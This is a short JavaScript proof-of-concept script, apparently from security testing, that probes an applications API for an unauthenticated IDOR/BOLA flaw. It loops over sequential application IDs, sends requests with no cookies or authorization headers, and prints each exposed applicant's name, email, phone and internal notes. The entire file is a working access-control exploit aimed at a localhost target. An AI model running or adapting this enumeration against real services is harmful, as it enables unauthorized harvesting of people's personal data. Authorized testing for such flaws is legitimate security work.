// PoC: Unauthenticated IDOR / BOLA Parameter Fuzzer
// Target: /api/v1/applications?appId=DT-2026-XXX

const BASE_URL = "http://localhost:3000/api/v1/applications";
const TEST_IDS = ["DT-2026-001", "DT-2026-002", "DT-2026-003", "DT-2026-004"];

async function runFuzzer() {
  console.log("[*] Starting Unauthenticated IDOR Fuzzer...\n");

  for (const appId of TEST_IDS) {
    const url = `${BASE_URL}?appId=${appId}`;
    try {
      // Sending request with NO cookies or Authorization headers
      const response = await fetch(url);
      if (response.status === 200) {
        const json = await response.json();
        console.log(`[+] VULNERABLE (200 OK) -> ${appId}`);
        console.log(`    Name:  ${json.data.name}`);
        console.log(`    Email: ${json.data.email}`);
        console.log(`    Phone: ${json.data.phone}`);
        console.log(`    Notes: ${json.data.internal_notes}\n`);
      } else {
        console.log(`[-] ${appId} -> HTTP ${response.status} (Not Found)\n`);
      }
    } catch (err) {
      console.error(`[!] Error testing ${appId}:`, err.message);
    }
  }

  console.log("[*] Fuzzing complete.");
}

runFuzzer();